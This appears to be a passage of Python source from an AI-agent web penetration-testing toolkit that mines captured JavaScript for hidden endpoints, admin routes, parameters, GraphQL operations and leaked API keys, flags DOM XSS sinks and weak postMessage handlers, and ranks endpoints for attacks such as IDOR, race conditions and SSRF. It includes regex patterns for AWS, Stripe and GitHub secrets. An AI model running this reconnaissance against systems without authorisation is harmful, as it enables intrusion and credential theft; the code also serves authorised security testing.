                    and isinstance(page, str)
                    and page.startswith("/")
                    and page not in _IGNORED_NEXTJS_ROUTES
                ):
                    discovered.add(page)
        except (json.JSONDecodeError, ValueError, KeyError):
            continue
    return discovered


def _scan_nextjs_manifest(content: str, base_url: str | None = None) -> list[str]:
    """Extract route tables and dynamic paths from Next.js / Nuxt build manifests."""
    discovered = (
        _extract_nextjs_sorted_pages(content)
        | _extract_nextjs_build_keys(content)
        | _extract_nextjs_ssg_manifest(content)
        | _extract_nextjs_data_script(content)
    )
    if not base_url:
        return sorted(discovered)
    return sorted(urllib.parse.urljoin(base_url, r) for r in discovered)


_MANIFEST_SENSITIVE_TOKENS = (
    "/admin",
    "/internal",
    "/manage",
    "/superuser",
    "/debug",
    "/private",
    "/system",
    "/backoffice",
)


def _record_manifest_shadow_primitives(routes: list[str], source_surface: str) -> None:
    """Record high-value administrative/internal routes from JS manifests into blackboard."""
    try:
        for route in routes:
            route_lower = route.lower()
            if any(token in route_lower for token in _MANIFEST_SENSITIVE_TOKENS):
                add_primitive(
                    primitive_type="shadow_api_endpoint",
                    value=route,
                    source_surface=source_surface or "javascript_manifest",
                    description=(
                        f"Privileged/internal route '{route}' discovered in client-side framework "
                        f"manifest or bundle"
                    ),
                )
    except Exception:  # noqa: BLE001 - non-fatal telemetry logging
        logger.debug("Failed to record manifest shadow primitive", exc_info=True)


def _extract_nextjs_chunk_files(content: str, base_url: str | None = None) -> list[str]:
    """Extract unvisited JS chunk URLs from __BUILD_MANIFEST for high-value administrative pages."""
    if "__BUILD_MANIFEST" not in content:
        return []
    chunks: set[str] = set()
    for match in _BUILD_MANIFEST_ROUTE_KEYS.finditer(content):
        route = match.group(1).strip()
        route_lower = route.lower()
        if any(token in route_lower for token in _MANIFEST_SENSITIVE_TOKENS):
            array_str = _extract_nested_array(content, match.end() - 1)
            for chunk_match in re.finditer(r"""["']([^"']+\.js)["']""", array_str):
                chunk_path = chunk_match.group(1).strip().lstrip("/")
                full_chunk_path = (
                    f"/_next/{chunk_path}"
                    if not chunk_path.startswith("_next/")
                    else f"/{chunk_path}"
                )
                resolved = (
                    urllib.parse.urljoin(base_url, full_chunk_path)
                    if base_url
                    else full_chunk_path
                )
                chunks.add(resolved)
    return sorted(chunks)[:10]


def _extract_static_endpoints(content: str) -> set[str]:
    discovered: set[str] = set()
    for pattern in _ENDPOINT_PATTERNS:
        for match in pattern.finditer(content):
            ep = match.group(1).strip().rstrip(".,;)'\"`")
            if ep.startswith("//") or not ep.startswith("/"):
                continue
            if any(ep.lower().endswith(ext) for ext in _STATIC_EXTENSIONS):
                continue
            if 3 <= len(ep) <= 200:
                discovered.add(ep)
    return discovered


def _extract_template_endpoints(content: str) -> set[str]:
    discovered: set[str] = set()
    for match in _TEMPLATE_LITERAL_PATTERN.finditer(content):
        raw_ep = match.group(1).strip()
        ep = re.sub(r"\$\{[^}]+\}", "{param}", raw_ep).rstrip(".,;)'\"`")
        if ep.startswith("//") or not ep.startswith("/"):
            continue
        if any(ep.lower().endswith(ext) for ext in _STATIC_EXTENSIONS):
            continue
        if 3 <= len(ep) <= 200:
            discovered.add(ep)
    return discovered


def _extract_concat_endpoints(content: str) -> set[str]:
    discovered: set[str] = set()
    for match in _CONCAT_ENDPOINT_PATTERN.finditer(content):
        prefix = match.group(1).rstrip("/")
        suffix = match.group(2) or ""
        if suffix and not suffix.startswith(("/", "?")):
            suffix = "/" + suffix
        ep = f"{prefix}/{{param}}{suffix}".rstrip(".,;)'\"`")
        if ep.startswith("//") or not ep.startswith("/"):
            continue
        if any(ep.lower().endswith(ext) for ext in _STATIC_EXTENSIONS):
            continue
        if 3 <= len(ep) <= 200:
            discovered.add(ep)
    return discovered


def _scan_js_endpoints(content: str, base_url: str | None) -> list[str]:
    discovered: set[str] = set()

    # 1. Next.js / Nuxt manifest route tables
    manifest_routes = _scan_nextjs_manifest(content, base_url)
    if manifest_routes:
        discovered.update(manifest_routes)
        _record_manifest_shadow_primitives(manifest_routes, base_url or "javascript_manifest")

    # 2. Extract static, template literal, and concatenated endpoints
    raw_endpoints = (
        _extract_static_endpoints(content)
        | _extract_template_endpoints(content)
        | _extract_concat_endpoints(content)
    )
    for ep in raw_endpoints:
        resolved_ep = urllib.parse.urljoin(base_url, ep) if base_url else ep
        discovered.add(resolved_ep)

    # 3. Extract endpoints from client call sites
    for match in _AXIOS_CALL_PATTERN.finditer(content):
        resolved_ep = _resolve_call_site_endpoint(
            match.group(2), match.group(4), match.group(5), bool(match.group(3)), base_url
        )
        if resolved_ep:
            discovered.add(resolved_ep)

    for match in _FETCH_CALL_PATTERN.finditer(content):
        resolved_ep = _resolve_call_site_endpoint(
            match.group(1), match.group(3), match.group(4), bool(match.group(2)), base_url
        )
        if resolved_ep:
            discovered.add(resolved_ep)

    return sorted(discovered)[:500]


def _scan_js_endpoint_details(content: str, base_url: str | None = None) -> list[dict[str, Any]]:
    """Extract endpoints with inferred HTTP methods and call-site parameters."""
    discovered: dict[str, dict[str, Any]] = {}

    # 1. Axios & client HTTP calls: client.(get|post|put|patch|delete)('/api/...', data)
    for match in _AXIOS_CALL_PATTERN.finditer(content):
        method = match.group(1).upper()
        ep = _resolve_call_site_endpoint(
            match.group(2), match.group(4), match.group(5), bool(match.group(3)), base_url
        )
        if not ep:
            continue
        arg2 = match.group(6) or ""
        params = _extract_keys_from_object_literal(arg2)
        key = f"{method} {ep}"
        if key not in discovered:
            discovered[key] = {
                "endpoint": ep,
                "method": method,
                "params": params,
                "source": "client_call",
            }

    # 2. Fetch calls: fetch('/api/...', { method: 'POST', body: ... })
    for match in _FETCH_CALL_PATTERN.finditer(content):
        ep = _resolve_call_site_endpoint(
            match.group(1), match.group(3), match.group(4), bool(match.group(2)), base_url
        )
        if not ep:
            continue
        options_block = match.group(5) or ""
        method_match = re.search(
            r"""method\s*:\s*["']([A-Za-z]+)["']""", options_block, re.IGNORECASE
        )
        method = method_match.group(1).upper() if method_match else "GET"
        params = _extract_keys_from_object_literal(options_block)
        key = f"{method} {ep}"
        if key not in discovered:
            discovered[key] = {
                "endpoint": ep,
                "method": method,
                "params": params,
                "source": "fetch_call",
            }

    # 3. All other static / template / manifest routes default to GET or inferred method
    all_raw = _scan_js_endpoints(content, base_url)
    for ep in all_raw:
        already = any(v["endpoint"] == ep for v in discovered.values())
        if not already:
            inferred_m = "GET"
            lower_ep = ep.lower()
            if any(k in lower_ep for k in ("create", "add", "insert", "upload")):
                inferred_m = "POST"
            elif any(k in lower_ep for k in ("update", "edit", "modify", "save")):
                inferred_m = "PUT"
            elif any(k in lower_ep for k in ("delete", "remove", "destroy", "revoke")):
                inferred_m = "DELETE"
            key = f"{inferred_m} {ep}"
            discovered[key] = {
                "endpoint": ep,
                "method": inferred_m,
                "params": [],
                "source": "manifest_or_string",
            }

    return list(discovered.values())[:500]


_PROVIDER_SECRET_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("google_api_key", re.compile(r"\bAIza[0-9A-Za-z\-_]{35}\b")),
    ("aws_access_key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("stripe_key", re.compile(r"\b(?:sk|pk|rk)_(?:live|test)_[0-9a-zA-Z]{24,}\b")),
    ("github_token", re.compile(r"\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9_]{36,}\b")),
    (
        "slack_webhook",
        re.compile(
            r"https://hooks\.slack\.com/services/T[a-zA-Z0-9_]+/B[a-zA-Z0-9_]+/[a-zA-Z0-9_]+"
        ),
    ),
    ("firebase_db", re.compile(r"https://[a-z0-9\-]+\.firebaseio\.com")),
    (
        "bearer_jwt",
        re.compile(
            r"\bBearer\s+(ey[A-Za-z0-9\-_=]+\.[A-Za-z0-9\-_=]+(?:\.[A-Za-z0-9\-_=]+)?)\b"
        ),
    ),
    (
        "token_or_secret",
        re.compile(
            r"""(?:api[_-]?key|secret|token|access[_-]?token|auth[_-]?token)\s*[:=]\s*['"]([a-zA-Z0-9_\-./+=]{16,})['"]""",
            re.IGNORECASE,
        ),
    ),
)

_PARAM_PATTERNS = [
    re.compile(r"""[?&]([a-zA-Z0-9_\-]{2,32})="""),
    re.compile(r"""\.get\(['"]([a-zA-Z0-9_\-]{2,32})['"]\)"""),
    re.compile(r"""\b(?:params|query|searchParams)\[['"]([a-zA-Z0-9_\-]{2,32})['"]\]"""),
]


def _scan_js_params(content: str) -> list[str]:
    discovered: set[str] = set()
    for pattern in _PARAM_PATTERNS:
        for match in pattern.finditer(content):
            p = match.group(1).strip()
            if 2 <= len(p) <= 32:
                discovered.add(p)
    return sorted(discovered)[:100]


def _scan_js_secrets(content: str) -> list[dict[str, Any]]:
    secrets: list[dict[str, Any]] = []
    ignored = {
        "undefined",
        "null",
        "bearer",
        "example",
        "placeholder",
        "xxx",
        "process.env",
        "string",
    }
    seen_previews: set[str] = set()

    for sec_type, pattern in _PROVIDER_SECRET_PATTERNS:
        for match in pattern.finditer(content):
            val = (
                match.group(1) if match.lastindex and match.lastindex >= 1 else match.group(0)
            ).strip()
            val_lower = val.lower()
            if val_lower in ignored or val_lower.startswith(("process.env", "placeholder")):
                continue
            masked = f"{val[:4]}...{val[-4:]}" if len(val) >= 8 else "***"
            if masked in seen_previews:
                continue
            seen_previews.add(masked)
            secrets.append({"type": sec_type, "masked_preview": masked, "length": len(val)})
            if len(secrets) >= 20:
                break
        if len(secrets) >= 20:
            break
    return secrets


_GRAPHQL_OP_PATTERNS = [
    re.compile(
        r"""\b(?:query|mutation|subscription)\s+([A-Za-z0-9_]{2,64})\b\s*(?:\([^)]*\))?\s*\{"""
    ),
    re.compile(
        r"""operationName\s*[:=]\s*["']([A-Za-z0-9_]{2,64})["']"""
    ),
    re.compile(
        r"""name\s*:\s*["']([A-Za-z0-9_]{2,64})["'],\s*kind\s*:\s*["']OperationDefinition["']"""
    ),
]

_GQL_IGNORE_NAMES = frozenset(
    {"webpack", "default", "undefined", "function", "anonymous", "null", "query", "mutation"}
)


def _scan_js_graphql_ops(content: str) -> list[str]:
    ops: set[str] = set()
    for pattern in _GRAPHQL_OP_PATTERNS:
        for match in pattern.finditer(content):
            name = match.group(1).strip()
            if 2 <= len(name) <= 64 and name.lower() not in _GQL_IGNORE_NAMES:
                ops.add(name)
    return sorted(ops)[:100]


_DOM_XSS_SINKS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("eval_execution", re.compile(r"""\b(?:eval|Function)\s*\(([^)]+)\)""")),
    ("document_write", re.compile(r"""\bdocument\.write(?:ln)?\s*\(([^)]+)\)""")),
    ("inner_outer_html", re.compile(r"""\.(?:innerHTML|outerHTML)\s*=\s*([^;\n]+)""")),
    (
        "location_navigation",
        re.compile(r"""(?:window\.)?location\.(?:href|replace|assign)\s*=\s*([^;\n]+)"""),
    ),
    ("jquery_html", re.compile(r"""\$\([^)]+\)\.(?:html|append|prepend)\s*\(([^)]+)\)""")),
)

_DOM_SOURCES = (
    "location.search",
    "location.hash",
    "location.href",
    "document.referrer",
    "window.name",
    "document.cookie",
    "event.data",
)


def _scan_dom_xss_sinks(content: str) -> list[dict[str, Any]]:
    """Detect client-side DOM execution sinks and DOM source flows in JavaScript."""
    findings: list[dict[str, Any]] = []
    seen: set[str] = set()

    for sink_type, pattern in _DOM_XSS_SINKS:
        for match in pattern.finditer(content):
            snippet = match.group(0).strip()[:100]
            arg = match.group(1).strip() if match.lastindex and match.lastindex >= 1 else ""
            if snippet in seen:
                continue
            seen.add(snippet)

            matched_sources = [src for src in _DOM_SOURCES if src in arg or src in snippet]
            severity = "critical" if matched_sources else "medium"
            findings.append(
                {
                    "sink_type": sink_type,
                    "snippet": snippet,
                    "sources_detected": matched_sources,
                    "severity": severity,
                }
            )
            if len(findings) >= 20:
                break
        if len(findings) >= 20:
            break
    return findings


_POSTMESSAGE_PATTERN = re.compile(
    r"""(?:window\.)?addEventListener\s*\(\s*["']message["']\s*,\s*(?:function\s*\(([a-zA-Z0-9_,\s]*)\)|(?:\(?([a-zA-Z0-9_]+)\)?\s*=>))\s*\{([\s\S]{1,600}?)\}"""
)


def _scan_postmessage_handlers(content: str) -> list[dict[str, Any]]:
    """Analyze postMessage event listeners for missing or insecure origin validation."""
    handlers: list[dict[str, Any]] = []
    seen: set[str] = set()

    for match in _POSTMESSAGE_PATTERN.finditer(content):
        param_name = (match.group(1) or match.group(2) or "e").strip().split(",")[0].strip()
        body = match.group(3)
        preview = match.group(0)[:120]
        if preview in seen:
            continue
        seen.add(preview)

        has_origin_check = f"{param_name}.origin" in body or "origin" in body.lower()
        loose_regex_check = bool(
            re.search(rf"""{param_name}\.origin\.(?:indexOf|includes|endsWith)\s*\(""", body)
        )
        has_sink = any(
            sink in body
            for sink in ("eval(", ".innerHTML", "location.href", "document.write")
        )

        if not has_origin_check:
            handlers.append(
                {
                    "issue": "missing_origin_validation",
                    "severity": "critical" if has_sink else "high",
                    "snippet": preview,
                    "has_execution_sink": has_sink,
                    "description": (
                        "postMessage handler processes messages without verifying event.origin."
                    ),
                }
            )
        elif loose_regex_check:
            handlers.append(
                {
                    "issue": "loose_origin_validation",
                    "severity": "high" if has_sink else "medium",
                    "snippet": preview,
                    "has_execution_sink": has_sink,
                    "description": (
                        "postMessage handler uses weak origin check "
                        "(.indexOf/.includes/.endsWith) susceptible to spoofing."
                    ),
                }
            )
        if len(handlers) >= 15:
            break
    return handlers


def _categorize_endpoints(endpoints: list[str]) -> dict[str, list[str]]:
    high_impact: list[str] = []
    mutations: list[str] = []
    export_and_files: list[str] = []
    general: list[str] = []

    high_impact_keywords = (
        "admin", "auth", "login", "oauth", "token", "user", "account", "role",
        "permission", "privilege", "internal", "secret", "config", "settings",
        "tenant", "billing", "subscription", "profile", "password", "session",
        "sso", "saml", "invite", "credential", "vault", "graphql"
    )
    mutation_keywords = (
        "create", "update", "delete", "post", "put", "patch", "remove", "add",
        "destroy", "insert", "modify", "edit", "revoke", "grant", "save", "set"
    )
    export_keywords = (
        "export", "download", "backup", "dump", "report", "file", "document", "upload"
    )

    for ep in endpoints:
        lower = ep.lower()
        matched = False
        if any(k in lower for k in high_impact_keywords):
            high_impact.append(ep)
            matched = True
        if any(k in lower for k in mutation_keywords):
            mutations.append(ep)
            matched = True
        if any(k in lower for k in export_keywords):
            export_and_files.append(ep)
            matched = True
        if not matched:
            general.append(ep)

    return {
        "high_impact_candidates": high_impact,
        "data_mutation_candidates": mutations,
        "export_and_file_candidates": export_and_files,
        "general_endpoints": general,
    }


def _categorize_params(params: list[str]) -> dict[str, list[str]]:
    sensitive_keywords = (
        "id", "uuid", "user", "account", "tenant", "org", "site", "role",
        "token", "key", "secret", "auth", "email", "redirect", "url", "dest",
        "path", "file", "query", "filter", "search", "cmd", "exec", "target"
    )
    sensitive = [p for p in params if any(k in p.lower() for k in sensitive_keywords)]
    return {
        "sensitive_parameters": sensitive,
        "all_parameters": params,
    }


_WORKFLOW_CLUSTER_DEFS: tuple[tuple[str, tuple[str, ...], str], ...] = (
    (
        "tenant_org_rbac_workflow",
        (
            "org",
            "organization",
            "tenant",
            "team",
            "workspace",
            "member",
            "invite",
            "role",
            "permission",
            "group",
            "acl",
            "admin",
        ),
        (
            "Run seed_principal_workflow_traffic -> harvest_erg_from_traffic -> "
            "audit_access_matrix -> test_relational_idor (hybrid container swap & nested FK injection)."
        ),
    ),
    (
        "identity_auth_oauth_workflow",
        (
            "auth",
            "oauth",
            "oidc",
            "sso",
            "saml",
            "login",
            "token",
            "password",
            "reset",
            "mfa",
            "totp",
            "session",
            "apikey",
            "register",
        ),
        (
            "Run audit_oauth_sso_flow (state fixation, redirect_uri, scope escalation, "
            "JWT email_verified claim collisions) and audit_password_reset_flow."
        ),
    ),
    (
        "billing_financial_workflow",
        (
            "billing",
            "subscription",
            "invoice",
            "payment",
            "checkout",
            "coupon",
            "promo",
            "credit",
            "wallet",
            "transfer",
            "plan",
            "order",
            "refund",
            "balance",
        ),
        (
            "Run audit_business_logic_invariants and send_race_burst on coupon/redemption/transfer "
            "mutations, plus cross-principal BOLA checks on billing/invoice endpoints."
        ),
    ),
    (
        "async_ssrf_webhook_export_workflow",
        (
            "webhook",
            "import",
            "export",
            "pdf",
            "report",
            "render",
            "fetch",
            "proxy",
            "upload",
            "preview",
            "integration",
            "avatar",
            "document",
        ),
        (
            "Run configure_callback_endpoint -> audit_ssrf_boundary and "
            "audit_renderer_and_upload_sinks for second-order SSRF, PDF/renderer RCE, and Blind XSS."
        ),
    ),
)

_MUTATION_HINT_WORDS: tuple[str, ...] = (
    "create",
    "update",
    "delete",
    "add",
    "remove",
    "set",
    "edit",
    "invite",
    "grant",
    "revoke",
    "transfer",
    "mutation",
    "post",
    "put",
    "patch",
)


def group_endpoints_into_workflow_clusters(
    endpoints: list[str],
    graphql_ops: list[str] | None = None,
    dom_sinks: list[dict[str, Any]] | None = None,
    pm_handlers: list[dict[str, Any]] | None = None,
) -> list[dict[str, Any]]:
    """Group discovered endpoints into prioritized business workflow clusters to prevent token burn."""
    gql_list = list(graphql_ops or [])
    assigned_eps: set[str] = set()
    clusters: list[dict[str, Any]] = []

    for cluster_name, keywords, mission in _WORKFLOW_CLUSTER_DEFS:
        matched_eps = [
            ep for ep in endpoints if any(kw in ep.lower() for kw in keywords)
        ]
        matched_gql = [
            op for op in gql_list if any(kw in op.lower() for kw in keywords)
        ]
        if not matched_eps and not matched_gql:
            continue
        assigned_eps.update(matched_eps)
        mutation_count = sum(
            1
            for item in (*matched_eps, *matched_gql)
            if any(mw in item.lower() for mw in _MUTATION_HINT_WORDS)
        )
        id_param_count = sum(
            1
            for ep in matched_eps
            if "{" in ep or ":" in ep.split("//")[-1] or "_id" in ep.lower() or "id" in ep.lower()
        )
        priority_score = (
            len(matched_eps)
            + (mutation_count * 3)
            + (id_param_count * 2)
            + (len(matched_gql) * 2)
        )
        clusters.append(
            {
                "workflow_cluster": cluster_name,
                "priority_score": priority_score,
                "endpoint_count": len(matched_eps),
                "mutation_candidate_count": mutation_count,
                "sample_endpoints": matched_eps[:20],
                "graphql_operations": matched_gql[:15],
                "recommended_solver_mission": mission,
            }
        )

    remaining_crud = [
        ep
        for ep in endpoints
        if ep not in assigned_eps
        and any(tok in ep.lower() for tok in ("/api/", "/v1/", "/v2/", "/v3/", "/graphql", "{", ":"))
    ]
    if remaining_crud:
        mutation_count = sum(
            1 for ep in remaining_crud if any(mw in ep.lower() for mw in _MUTATION_HINT_WORDS)
        )
        id_param_count = sum(1 for ep in remaining_crud if "{" in ep or "id" in ep.lower())
        clusters.append(
            {
                "workflow_cluster": "core_resource_crud_workflow",
                "priority_score": len(remaining_crud) + (mutation_count * 3) + (id_param_count * 2),
                "endpoint_count": len(remaining_crud),
                "mutation_candidate_count": mutation_count,
                "sample_endpoints": remaining_crud[:20],
                "graphql_operations": gql_list[:15],
                "recommended_solver_mission": (
                    "Run seed_principal_workflow_traffic -> audit_access_matrix (write-path "
                    "POST/PUT/PATCH/DELETE + read BOLA) and test_mass_assignment."
                ),
            }
        )

    sinks = list(dom_sinks or [])
    handlers = list(pm_handlers or [])
    if sinks or handlers:
        clusters.append(
            {
                "workflow_cluster": "client_dom_cspt_postmessage_workflow",
                "priority_score": (len(sinks) * 3) + (len(handlers) * 4),
                "endpoint_count": len(sinks) + len(handlers),
                "mutation_candidate_count": len(handlers),
                "sample_endpoints": [
                    str(x.get("sink") or x.get("issue") or "dom_sink")
                    for x in (*sinks[:5], *handlers[:5])
                ],
                "graphql_operations": [],
                "recommended_solver_mission": (
                    "Run trace_dom_xss_sinks (schema-matched postMessage + CSPT fetch/XHR "
                    "sink hooking) and audit_stored_and_blind_xss."
                ),
            }
        )

    clusters.sort(key=lambda c: int(c.get("priority_score") or 0), reverse=True)
    return clusters


_STANDARD_ROOT_PROBES: tuple[tuple[str, str], ...] = (
    ("me", "query { me { id email name role } }"),
    ("viewer", "query { viewer { id email role permissions } }"),
    ("currentUser", "query { currentUser { id email role } }"),
    ("user", "query { user { id email } }"),
    ("users", "query { users { id email } }"),
    ("account", "query { account { id name } }"),
    ("accounts", "query { accounts { id name } }"),
    ("organization", "query { organization { id name } }"),
    ("organizations", "query { organizations { id name } }"),
    ("invitations", "query { invitations { id email token } }"),
    ("systemStatus", "query { systemStatus }"),
    ("version", "query { version }"),
    ("health", "query { health }"),
)


@function_tool(timeout=60)
async def extract_endpoints_from_js(
    ctx: RunContextWrapper,
    request_id: str | None = None,
    js_content: str | None = None,
    base_url: str | None = None,
) -> str:
    """Extract hidden API endpoints, routes, parameters, and secrets from JavaScript.

    Parses client-side JavaScript (e.g. Next.js chunks, React bundles, Webpack packs)
    to discover hidden attack surfaces: REST routes, internal GraphQL endpoints,
    admin paths, URL parameters, and sensitive credentials/tokens.

    Args:
        request_id: Optional ID of a captured HTTP response from ``list_requests``
            containing JavaScript.
        js_content: Optional raw JavaScript string to analyze directly without
            fetching a captured response.
        base_url: Optional base URL (e.g. "https://target.com") used to resolve
            relative paths to full URLs.
    """
    try:
        content = js_content
        if not content and request_id:
            client = await _ctx_client(ctx)
            if client is None:
                return _no_client()
            result = await _call(
                client,
                lambda client: caido_api.get_request_with_client(
                    client, request_id, part="response"
                ),
            )
            if result is None or result.response is None or result.response.raw is None:
                return json.dumps(
                    {"success": False, "error": f"Response {request_id} not found or empty"},
                    ensure_ascii=False,
                    default=str,
                )
            resp = caido_api.parse_raw_response(result.response.raw, max_chars=10_485_760)
            content = (resp or {}).get("body") or result.response.raw.decode(
                "utf-8", errors="replace"
            )

        if not content or not content.strip():
            return json.dumps(
                {
                    "success": False,
                    "error": "Either request_id or non-empty js_content must be provided",
                },
                ensure_ascii=False,
                default=str,
            )

        endpoints = _scan_js_endpoints(content, base_url)
        endpoint_details = _scan_js_endpoint_details(content, base_url)
        _record_manifest_shadow_primitives(
            endpoints,
            base_url or (f"request_{request_id}" if request_id else "extract_endpoints_from_js"),
        )
        params = _scan_js_params(content)
        secrets = _scan_js_secrets(content)
        graphql_ops = _scan_js_graphql_ops(content)
        dom_xss_sinks = _scan_dom_xss_sinks(content)
        postmessage_handlers = _scan_postmessage_handlers(content)
        categorized_endpoints = _categorize_endpoints(endpoints)
        categorized_params = _categorize_params(params)
        workflow_clusters = group_endpoints_into_workflow_clusters(
            endpoints=endpoints,
            graphql_ops=graphql_ops,
            dom_sinks=dom_xss_sinks,
            pm_handlers=postmessage_handlers,
        )

        return json.dumps(
            {
                "success": True,
                "total_endpoints": len(endpoints),
                "endpoints": endpoints,
                "endpoint_details": endpoint_details[:100],
                "workflow_clusters": workflow_clusters,
                "high_impact_endpoints": categorized_endpoints["high_impact_candidates"][:50],
                "data_mutation_candidates": categorized_endpoints["data_mutation_candidates"][:50],
                "export_and_file_candidates": (
                    categorized_endpoints["export_and_file_candidates"][:25]
                ),
                "graphql_operations": graphql_ops,
                "total_parameters": len(params),
                "parameters": params,
                "sensitive_parameters": categorized_params["sensitive_parameters"][:50],
                "potential_secrets": secrets,
                "dom_xss_sinks": dom_xss_sinks,
                "postmessage_handlers": postmessage_handlers,
            },
            ensure_ascii=False,
            default=str,
        )
    except Exception as exc:  # noqa: BLE001
        return _err("extract_endpoints_from_js", exc)


async def _fetch_js_edges(caido_client: Client, max_files: int) -> list[Any]:
    edges: list[Any] = []
    try:
        conn = await caido_api.list_requests_with_client(
            caido_client,
            httpql_filter='req.ext.eq:"js" OR req.path.cont:".js"',
            first=max_files,
            sort_by="timestamp",
            sort_order="desc",
        )
        edges = list(getattr(conn, "edges", []) or [])
    except Exception:  # noqa: BLE001
        edges = []

    if not edges:
        try:
            conn_all = await caido_api.list_requests_with_client(
                caido_client,
                first=50,
                sort_by="timestamp",
                sort_order="desc",
            )
            for edge in getattr(conn_all, "edges", []) or []:
                req_obj = getattr(edge, "node", None) and getattr(edge.node, "request", None)
                path = str(getattr(req_obj, "path", "") or "")
                if ".js" in path.lower():
                    edges.append(edge)
        except Exception:  # noqa: BLE001
            logger.debug("Fallback JS edge search failed", exc_info=True)
    return edges


async def _process_js_edge(
    caido_client: Client,
    edge: Any,
    inferred_base_url: str | None,
    probe_source_maps: bool = True,
) -> tuple[
    set[str],
    list[dict[str, Any]],
    set[str],
    set[str],
    list[dict[str, Any]],
    list[dict[str, Any]],
    list[dict[str, Any]],
    list[str],
    bool,
    str | None,
]:
    node = getattr(edge, "node", None)
    req = getattr(node, "request", None) if node else None
    if req is None or not getattr(req, "id", None):
        return set(), [], set(), set(), [], [], [], [], False, inferred_base_url
    req_id = req.id

    if not inferred_base_url:
        host = getattr(req, "host", "")
        is_tls = getattr(req, "is_tls", True)
        port = getattr(req, "port", 443 if is_tls else 80)
        if host:
            scheme = "https" if is_tls else "http"
            port_str = (
                f":{port}"
                if (is_tls and port != 443) or (not is_tls and port != 80)
                else ""
            )
            inferred_base_url = f"{scheme}://{host}{port_str}"

    req_data = await caido_api.get_request_with_client(caido_client, req_id, part="response")
    if (
        req_data is None
        or getattr(req_data, "response", None) is None
        or getattr(req_data.response, "raw", None) is None
    ):
        return set(), [], set(), set(), [], [], [], [], False, inferred_base_url

    resp_parsed = caido_api.parse_raw_response(req_data.response.raw, max_chars=10_485_760)
    content = resp_parsed.get("body") if resp_parsed else None
    if not content:
        content = req_data.response.raw.decode("utf-8", errors="replace")

    if not content or len(content.strip()) < 20:
        return set(), [], set(), set(), [], [], [], [], False, inferred_base_url

    eps = set(_scan_js_endpoints(content, inferred_base_url))
    path_str = str(getattr(req, "path", "") or "")
    edge_source = f"{inferred_base_url or ''}{path_str}"
    _record_manifest_shadow_primitives(list(eps), edge_source)
    ep_details = _scan_js_endpoint_details(content, inferred_base_url)
    unvisited_chunks = _extract_nextjs_chunk_files(content, inferred_base_url)
    params = set(_scan_js_params(content))
    ops = set(_scan_js_graphql_ops(content))
    secrets = _scan_js_secrets(content)
    dom_sinks = _scan_dom_xss_sinks(content)
    pm_handlers = _scan_postmessage_handlers(content)

    had_sourcemap = False
    if probe_source_maps:
        try:
            from metis.tools.proxy.source_maps import (  # noqa: PLC0415
                _fetch_url_via_caido,
                _scan_routes_and_secrets,
                _scan_source_client_vulnerabilities,
                extract_sourcemap_url_from_js,
                parse_sourcemap_json,
            )

            map_url = extract_sourcemap_url_from_js(content, edge_source)
            if map_url:
                map_data = None
                if map_url.startswith("data:application/json;base64,"):
                    import base64  # noqa: PLC0415

                    b64_payload = map_url.split(",", 1)[1]
                    try:
                        decoded = base64.b64decode(b64_payload).decode("utf-8", errors="replace")
                        map_data = parse_sourcemap_json(decoded)
                    except (ValueError, UnicodeDecodeError):
                        map_data = None
                elif caido_client is not None:
                    raw_map = await _fetch_url_via_caido(caido_client, map_url)
                    if raw_map:
                        map_data = parse_sourcemap_json(raw_map)

                if map_data:
                    had_sourcemap = True
                    sources = [str(s) for s in (map_data.get("sources") or [])]
                    sources_content = [str(c) for c in (map_data.get("sourcesContent") or [])]
                    map_routes, map_admin_routes, map_secrets = _scan_routes_and_secrets(
                        sources, sources_content
                    )
                    map_sinks, map_pms = _scan_source_client_vulnerabilities(
                        sources, sources_content
                    )
                    eps.update(map_routes)
                    eps.update(map_admin_routes)
                    secrets.extend(map_secrets)
                    dom_sinks.extend(map_sinks)
                    pm_handlers.extend(map_pms)
                    if map_admin_routes:
                        _record_manifest_shadow_primitives(map_admin_routes, map_url)
        except Exception:  # noqa: BLE001
            logger.debug("Source map probe note for %s", edge_source, exc_info=True)

    return (
        eps,
        ep_details,
        params,
        ops,
        secrets,
        dom_sinks,
        pm_handlers,
        unvisited_chunks,
        had_sourcemap,
        inferred_base_url,
    )


@function_tool(timeout=120)
async def discover_api_surface(
    ctx: RunContextWrapper,
    base_url: str | None = None,
    max_js_files: int = 30,
    probe_source_maps: bool = True,
) -> str:
    """Discover hidden API surface, GraphQL operations, and sensitive parameters across JS bundles.

    Automatically scans captured JavaScript responses in Caido proxy history in a single turn.
    Extracts REST endpoints, HTTP methods, GraphQL operations, query/body parameters, and API secrets.
    Proactively checks for unminified Source Maps (.map) and unvisited Next.js framework chunks.

    Args:
        base_url: Optional base URL (e.g. "https://app.target.com") used to resolve
            relative paths to full URLs.
        max_js_files: Maximum number of JavaScript responses to fetch and analyze (default 30).
        probe_source_maps: Whether to automatically resolve and unpack .js.map source maps (default True).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()

    max_files = max(1, min(100, int(max_js_files)))

    async def _do_discover(caido_client: Client) -> dict[str, Any]:
        edges = await _fetch_js_edges(caido_client, max_files)
        if not edges:
            return {
                "success": True,
                "message": (
                    "No JavaScript files found in proxy history yet. Navigate the target "
                    "in agent_browser or crawl pages to capture JS assets."
                ),
                "total_js_files_scanned": 0,
                "total_endpoints_discovered": 0,
                "endpoint_details": [],
                "workflow_clusters": [],
                "high_impact_endpoints": [],
                "data_mutation_candidates": [],
                "graphql_operations": [],
                "sensitive_parameters": [],
                "potential_secrets": [],
                "source_maps_harvested": 0,
                "proactive_chunks_fetched": 0,
            }

        all_endpoints: set[str] = set()
        all_endpoint_details: list[dict[str, Any]] = []
        all_params: set[str] = set()
        all_graphql_ops: set[str] = set()
        all_secrets: list[dict[str, Any]] = []
        all_dom_sinks: list[dict[str, Any]] = []
        all_pm_handlers: list[dict[str, Any]] = []
        all_unvisited_chunks: set[str] = set()
        harvested_maps_count = 0
        scanned_count = 0
        inferred_base = base_url

        for edge in edges[:max_files]:
            (
                eps,
                ep_details,
                params,
                ops,
                secrets,
                dom_sinks,
                pm_handlers,
                unvisited_chunks,
                had_map,
                inferred_base,
            ) = await _process_js_edge(
                caido_client, edge, inferred_base, probe_source_maps=probe_source_maps
            )
            if had_map:
                harvested_maps_count += 1
            all_unvisited_chunks.update(unvisited_chunks)
            if eps or params or ops or secrets or dom_sinks or pm_handlers:
